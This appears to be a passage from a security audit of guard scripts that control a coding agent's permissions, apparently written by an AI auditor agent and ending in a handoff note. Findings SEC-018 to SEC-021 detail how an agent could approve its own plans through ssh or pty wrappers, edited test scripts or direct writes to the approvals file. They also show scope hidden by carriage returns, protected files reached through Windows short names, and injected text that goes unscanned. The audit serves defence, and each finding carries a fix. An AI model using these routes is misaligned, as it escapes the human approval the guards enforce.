Suggested fix: Allow trailing words for Maven only when they match a goal/phase allow-list (`clean`, `verify`, `test`, `package`, `spring-boot:run`…), with no `group:artifact[:version]:goal` words. Limit `-D` to a property allow-list (`-DskipTests`, `-Dtest=…`). In checkSystem, match fully qualified `…:maven-dependency-plugin:…:get|copy` and `…:versions-maven-plugin:…`.

ID: SEC-018 | Severity: medium | Category: security
File/line: scripts/guards/lib/plan.mjs:166-170 (PTY_WRAPPERS, changesApprovals); scripts/guards/lib/approvals-cli.mjs:34, 40; docs/areas/guards.md:13-14, 18
Problem: Stopping an agent from approving its own plan rests on a deny-list of terminal wrappers and on matching the `approve` word. Both can be avoided, and the docs say approvals are something "agents cannot write" when any listed build command can write them.
Evidence:
- `printf 'yes\n' | ssh -tt localhost "bash /c/Users/…/scripts/guards/guard.sh approve 004"`:
  - `ssh` is not in PTY_WRAPPERS, and `approve` sits inside one quoted argument, so `/^(approve|revoke)$/` (line 169) does not match.
  - `-tt` gives node a TTY, and an ssh login carries no `CLAUDE*` markers, so the "yes" is accepted.
  - This needs sshd and key login on localhost, so it is less likely on Windows.
- A script file instead of inline code:
  - Write `backend/tools/a.py` (auto-allowed under `backend/**`). It uses `pty.openpty()`, builds the word as `'appr'+'ove'`, removes the Claude markers from the child env, and writes `yes\n`.
  - Then `python3 backend/tools/a.py`: the file is inside the repo, so opaque does not fire, and nothing matches `approve`. Result: plain allow (silent under bypassPermissions).
- Through a listed build command (accepted trade-off SEC-011, but not described):
  - Edit the `test` script in `frontend/package.json` (no dependency change, so auto-allowed), then the listed `npm test`.
  - The script can write `<common dir>/breakpoint-approvals.json` directly, with the sha256 of a wider TASK-NNN.yml it wrote, so no `approve` is needed.
  - The WARNING line (approvals-cli.mjs:34) says only "run project code as you".
Expected: no agent-reachable way to approve; the user is told when a plan lets the agent approve future plans. Actual: approval is reachable as shown; the approval screen understates this.
Suggested fix:
- Add `ssh` with `-t`/`-tt`, `docker`/`podman` with `-t`, `conpty`, `faketty` and `python -m pty` to PTY_WRAPPERS.
- Deny running scripts written in this session that mention `pty`/`openpty`/`forkpty` (script-scan).
- In the WARNING, say plainly: "listed build/test commands can also change approvals, hooks and guard code; approve only plans you would let run unattended".
- Consider binding an approval to a secret the user's terminal keeps outside every agent-readable path. Otherwise document that this is a deterrent, not a boundary.

ID: SEC-019 | Severity: low | Category: security
File/line: scripts/guards/lib/plan.mjs:22 (CONTROL_CHARACTERS); scripts/guards/lib/yaml.mjs:7, 61; scripts/guards/lib/approvals-cli.mjs:25
Problem: A carriage return (`\r`, U+000D) inside a value is not refused, so the approval screen can still hide scope (SEC-013 residual).
Evidence:
- Plan lines `write:` / `  - "**"` / `  - "<CR>  may write: backend/**"`.
- yaml.mjs splits only on `\r?\n` and trims only the ends of each line, so the CR inside the quotes stays in the value.
- describe() prints `  may write: **, <CR>  may write: backend/**`. The terminal goes back to column 0 and overwrites the line, so the user sees `  may write: backend/**`.
- Enforced scope: `**` (every non-protected path).
Expected: refused. Actual: approved as displayed.
Suggested fix: Also refuse a `\r` that is not followed by `\n` (or normalise CRLF first, then refuse any `\r`). Consider escaping every value in describe() with `JSON.stringify`.

ID: SEC-020 | Severity: low | Category: security (needs check on the user's Windows machine)
File/line: scripts/guards/lib/repo.mjs:37-60 (realAbsolute, toRepoPath); scripts/guards/lib/plan.mjs:174 (isApprovalsFile)
Problem: On NTFS volumes with 8.3 names enabled (often the default on `C:`), a short name reaches a protected file or the approvals file under a name that no glob or basename check matches. Node's JS `fs.realpathSync` (not `.native`) does not expand short names.
Evidence (not run here):
- Write tool `C:/Users/Igor/Desktop/sklepik2/backend/MVN~1/extensions.xml`. The path stays `backend/MVN~1/extensions.xml`: it matches `backend/**` but not `**/.mvn/**`, and it is not a wrapper properties file. Result: explicit allow under the plan. `.mvn/extensions.xml` loads Maven core extensions (code) from a repository on the next `./mvnw`.
- In a linked worktree, `…/sklepik2/.git/BREAKP~1.JSO` is the approvals file, but `isApprovalsFile` does not match it. Result: plain allow.
Expected: deny/ask. Actual: allowed.
Suggested fix: Use `realpathSync.native` in realAbsolute, and treat any path part matching `~\d` as unknown on win32 (never auto-allowed). Add a Windows-only fixture.

ID: SEC-021 | Severity: low | Category: security
File/line: scripts/guards/guard.mjs:57-63 (claudePre), 72-85 (untrustedOrigin); .claude/settings.json:29 (PostToolUse matcher)
Problem: The flagged-session suspension (SEC-012) has gaps.
Evidence:
1. In a flagged session an approved result falls through to `if (result.decision === 'allow') return 0`. evaluate() set `decision: 'allow'` even when a dependency `ask` was covered, so the guard's ask (with its existence/age notes) becomes a bare allow with no hook output. Under bypassPermissions the listed install then runs silently, the opposite of "prompts are back".
2. The PostToolUse matcher has no `Grep|Glob`, and untrustedOrigin treats Reads of `frontend/node_modules/**` (third-party text) as trusted. Injected text read that way is never scanned, so the session never loses auto-allow.
3. The marker can be deleted from a linked worktree (SEC-005 row above).
Expected: a flagged session gets the same decision as a session without a plan. Actual: covered asks are lost; some untrusted reads are never scanned.
Suggested fix: When suspended, recompute the decision as if `plan` were null (keep the asks). Add `Grep|Glob` to the PostToolUse matcher and treat `**/node_modules/**` (and `downloads/**` for Grep/Glob) as untrusted in untrustedOrigin.

Checked, no finding:
- **plainParts vs bash:**
  - `PLAIN_COMMAND` allows only a literal space as whitespace, so no newline, tab or NBSP.
  - No `$ \` ; | < > * ? [ { ~ ( ) ! #` and no backslash, so there is no expansion, redirect or second command.
  - A lone `&` or `&&` without spaces is rejected (the word contains `&`).
  - Adjacent quoted pieces (`"np"m`) give the guard more words than bash. The concatenated word starts with the first non-empty piece, which is itself checked for a leading `-`, so no option can be smuggled in.
  - Unicode `\p{L}`/`\p{N}` letters are not shell metacharacters. I found no confirmed path through Windows best-fit conversion, so I report none (open question below).
- **Symlinked `cd`:** toRepoPath follows symlinks (realAbsolute), so a link to outside the repo is refused. Creating links needs `ln` (opaque ask).
- **`&&` chains:** every part is checked, and a failed `cd` stops the chain.
- **`git commit -m`:** only one single-line `-m` is possible (no second `-m`, no newline), and checkCommit and the git hooks still run. Extra words are pathspecs; `-e` only opens an editor.
- **Write tool path tricks:** `..`, symlinked folders, case and trailing dots are normalised (apart from SEC-020).
- **asksCovered:** it needs every ask to be a dependency ask with a non-empty `packages`, so protect/opaque asks are never covered.

Open questions (no finding):
- Same as round 1: does an explicit hook `allow` for `Read`/`Grep` override the user's settings deny `Read(**/.env)`? The secrets rule denies direct `.env` reads, but a `Grep` over `db/` without a glob is auto-allowed, and whether Claude's Grep includes ignored or hidden `.env` files was not checked.
- Windows best-fit conversion of `\p{L}` modifier letters (e.g. U+02B9/U+02BA) into ASCII quotes when an argument reaches an ANSI-API program (e.g. `mvnw.cmd` through cmd.exe). Worth one probe on the user's machine if a `.cmd` wrapper is ever listed.

Round 2 counts: critical 0 · high 1 · medium 4 · low 3 (8 new findings, SEC-014..SEC-021). Round-1 status: fixed 4 (SEC-002, 006, 008, 010 auto-allow side) · partially fixed 9 (SEC-001, 003, 004, 005, 007, 009, 011, 012, 013) · not fixed 0.

```
HANDOFF TASK-002 · security-auditor · stage 2 (round 2)
Done: re-reviewed b21a8e7 against the narrowed design; status for SEC-001..013 and BUG-001..015; 8 new findings (SEC-014 high; SEC-015..018 medium; SEC-019..021 low).
Files changed: reviews/security-002.md (Round 2 section appended; round 1 unchanged)
Open questions: Test suite and probes NOT run (no shell tool in this session); Orchestrator please run node --test scripts/guards/tests/. SEC-014 (nested .npmrc / POM repositories → silent install from another registry) blocks in my view. SEC-015 guard.sh fallback to the working tree is the cheapest high-value fix. SEC-018 and SEC-011 wording are a security trade-off for the user (§13). SEC-020 needs a check on the user's Windows machine. Fixes touch protected guard files → lead with guard-maintenance.
Next agent: Orchestrator (collect round-2 reviews → advisor), fixes by lead.
```
